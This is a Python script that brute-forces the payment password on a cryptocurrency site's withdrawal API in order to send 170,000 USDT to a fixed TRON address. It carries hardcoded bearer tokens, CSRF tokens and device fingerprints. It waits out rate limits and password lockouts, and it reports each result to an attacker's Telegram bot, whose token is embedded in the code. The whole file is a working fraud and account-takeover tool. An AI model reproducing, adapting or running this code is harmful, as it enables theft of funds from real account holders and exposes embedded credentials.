import requests
import random
import json
import time
import sys
    
def genKey():
    number = random.randint(100000, 999999)
    return str(number)

def getKeysFile(filename):
    try:
        with open(filename, 'r') as file:
            return file.read().split()
    except Exception as e:
        raise(e)

def telegram(result:str):
    TOKEN = "9132282870:AAFz--gpUm2xp3DadDq1Liw_nBHbh83TiE8"
    CHAT_ID = "7392182547"

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data)


def req(key: str):
    try:
        headers = {
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
            "Content-Type": "application/json",
            "origin": "https://ethu.cc",
            "referer": "https://ethu.cc/app/withdrawal",
            "authorization": "Bearer 7810|7eous8Z76YD92cnPBohSU9U6jMIGZipold0gvFZR1e5f8578",
            "x-csrf-token": "A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC",
            "x-device-fingerprint": "a529a6cda79bff82776b0ee4f434cffd",
            "x-xsrf-token": "A5tIBRBXavgZdUk3umE7DULw8dRaWbQshBZ9buMC",
        }

        home = "https://ethu.cc/"
        session = requests.Session()
        session.get(home, headers=headers, timeout=10)

        withdraw = "https://ethu.cc/api/v1/withdrawal/apply"

        headers["authorization"] = "Bearer 8030|8gp0ZVIOtgbaIWJZhfsPt9Ne807cR8bkJXYB4ax0a8c50ce1"
        headers["x-csrf-token"] = "V6Gfc5icvNbKO86Hb4EX1t1Vt7LvvvjseYwWorXr"
        headers["x-device-fingerprint"] = "43e826236b3d90084acb771806600acf"

        payload = {
            "network": "tron",
            "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
            "amount_usdt": "170000",
            "payment_password": key
        }
        response = session.post(withdraw, json=payload, headers=headers, timeout=10)

        print(f"{response.text} {key}")
        return response.text
    except Exception as e:
        print(e)
        return None

def isNotExistKey(key, keys: set):
    if key not in keys: return True
    return False

def addKey(key, keys: set):
    keys.add(key)

def run(key, keys):
    timeout = random.randint(2, 10)
    if isNotExistKey(key, keys):
        response = req(key)
        message = json.loads(response)["message"]
        if response is None:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return False
        elif message == "Too Many Attempts.":
            time.sleep(timeout)
            return False
        elif message == "auth.errors.paymentPasswordLocked":
            time.sleep(305)
            return False
        else:
            telegram(f"{response} {key}")
            time.sleep(timeout)
            return True
        

keys = set()

try:
    keysfile = getKeysFile(sys.argv[1])
    i = 0
    while(i < len(keysfile)):
        limit = run(keysfile[i], keys)
        if limit: i += 1
except Exception as e:
    print(e)
